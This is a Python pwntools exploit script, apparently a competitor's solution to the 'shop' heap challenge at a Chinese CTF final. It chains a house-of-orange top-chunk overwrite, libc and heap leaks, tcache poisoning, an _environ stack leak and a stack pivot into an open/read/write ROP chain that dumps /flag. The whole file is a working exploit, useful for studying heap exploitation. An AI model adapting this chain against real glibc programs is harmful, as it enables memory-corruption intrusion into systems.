#!/usr/bin/env python3
# 第三届「长城杯」防护赛总决赛 · CreditMarket / shop · 作者 exp（foxmiao 原样保留）
# 目标：GLIBC 2.43（Ubuntu 26.04）。二进制名 ./shop
# 依赖：本地需 ./shop 与对应 libc.so.6（作者用 /root/glibc-all-in-one/libs/2.43-2ubuntu2_amd64/libc.so.6）
from pwn import *  # type: ignore

context.terminal = ["wt.exe", "-w", "0", "split-pane", "bash", "-c"]
file_name = "./shop"
libc_position = "/root/glibc-all-in-one/libs/2.43-2ubuntu2_amd64/libc.so.6"
remote_addr = ""
remote_port = ""

e = ELF(f"{file_name}")
context.binary = e
context.log_level = "debug"  # error/debug

if args.REMOTE:
    p = remote(remote_addr, remote_port)
elif args.GDB:
    gdbscript = """
b *$rebase(0x12AB)
"""
    p = gdb.debug(file_name, gdbscript=gdbscript)
else:
    p = process(file_name)

if libc_position != "":
    libc = ELF(f"{libc_position}")

sd = lambda a: p.send(a)
sl = lambda a: p.sendline(a)
rc = lambda a=4096: p.recv(a)
rl = lambda: p.recvline()
ru = lambda a: p.recvuntil(a)
uu32 = lambda a: u32(a.ljust(4, b"\x00"))
uu64 = lambda a: u64(a.ljust(8, b"\x00"))
sh = lambda: p.interactive()
slog = lambda name, addr: log.success(f"{name} ==> {hex(addr)}")


def debug(cmd=""):
    if not args.REMOTE:
        gdb.attach(p, cmd)
        pause()


def wait():
    ru(b">")


def add(a, b):
    wait()
    sl(b"1")
    ru(b"ex:")
    sl(str(a).encode())
    ru(b"ze:")
    sl(str(b).encode())


def edit(a, b):
    wait()
    sl(b"2")
    ru(b"ex:")
    sl(str(a).encode())
    ru(b"nt:")
    sd(b)


def put(a):
    wait()
    sl(b"3")
    ru(b"ex:")
    sl(str(a).encode())


def dell(a):
    wait()
    sl(b"4")
    ru(b"ex:")
    sl(str(a).encode())


def safe(a, b):
    """tcache safe-linking 编码：b ^ (a >> 12)"""
    return b ^ (a >> 12)


# ---------- 阶段 0：堆风水 ----------
add(4, 0x200)
add(3, 0x28)
dell(3)
add(0, 0x38)
edit(0, b"A" * 0x38 + p64(0xA81))   # house of orange：改 top chunk size
add(1, 0xCE0)                        # 申请超过伪造 top -> old top 走 _int_free_chunk 进 unsorted

# ---------- 阶段 1：泄 libc ----------
edit(0, b"A" * 0x40)
put(0)                               # 越界读
ru(b"A" * 0x40)
libc_base = uu64(rc(6)) - 0x212AC8
slog(b"libc", libc_base)

# ---------- 阶段 2：泄 heap ----------
edit(4, b"a" * 0x210)
put(4)
ru(b"a" * 0x210)
heap_base = uu64(rc(5)) << 12
slog(b"heap", heap_base)

flag_addr = heap_base + 0x300
pop_rdi = libc_base + 0x11BCFA
pop_rsi = libc_base + 0x5C2E7
pop_rdx = libc_base + 0xE87BD
open_addr = libc_base + libc.sym["open"]
read_addr = libc_base + libc.sym["read"]
write_addr = libc_base + libc.sym["write"]

# ---------- 阶段 3：堆上布置 ORW 链 ----------
orw = (
    p64(0)
    + p64(libc_base + 0x0289FE)     # 栈对齐
    + p64(pop_rdi)
    + p64(flag_addr)
    + p64(pop_rsi)
    + p64(0)
    + p64(open_addr)
)
orw += (
    p64(pop_rdi)
    + p64(3)
    + p64(pop_rsi)
    + p64(heap_base + 0x20)
    + p64(pop_rdx)
    + p64(0x20)
    + p64(read_addr)
)
orw += (
    p64(pop_rdi)
    + p64(1)
    + p64(pop_rsi)
    + p64(heap_base + 0x20)
    + p64(pop_rdx)
    + p64(0x20)
    + p64(write_addr)
)

# ---------- 阶段 4：向 tcache_perthread_struct 的 entries 投毒 ----------
edit(
    4,
    b"a" * 0x100
    + orw
    + b"a" * (0x100 - len(orw))
    + p64(0)
    + p64(0x31)
    + p64(
        safe(
            heap_base + 0x210,      # 当前 tcache 块地址
            0x2F0 + heap_base,      # tcache_perthread_struct 中 entries 数组地址
        )
    ),
)
add(5, 0x20)
add(6, 0x20)

# ---------- 阶段 5：泄 _environ 得 stack ----------
# calloc 会清零内存，且要满足 16 字节对齐，故取 _environ - 0x38
edit(6, p64(libc_base + libc.sym["_environ"] - 0x38))
add(7, 0x20)
edit(7, b"a" * 0x38)
put(7)
ru(b"a" * 0x38)
stack = uu64(rc(6))
slog("stack", stack)

ret_addr = stack - 0x218 - 0x30
slog("return", ret_addr)

# ---------- 阶段 6：改返回地址 + 栈迁移 ----------
edit(6, p64(ret_addr) + p64(0) + b"/flag\x00\x00\x00")
add(2, 0x20)
edit(
    2,
    p64(heap_base + 0x110) + p64(libc_base + 0x29BB0),   # leave; ret
)

sh()
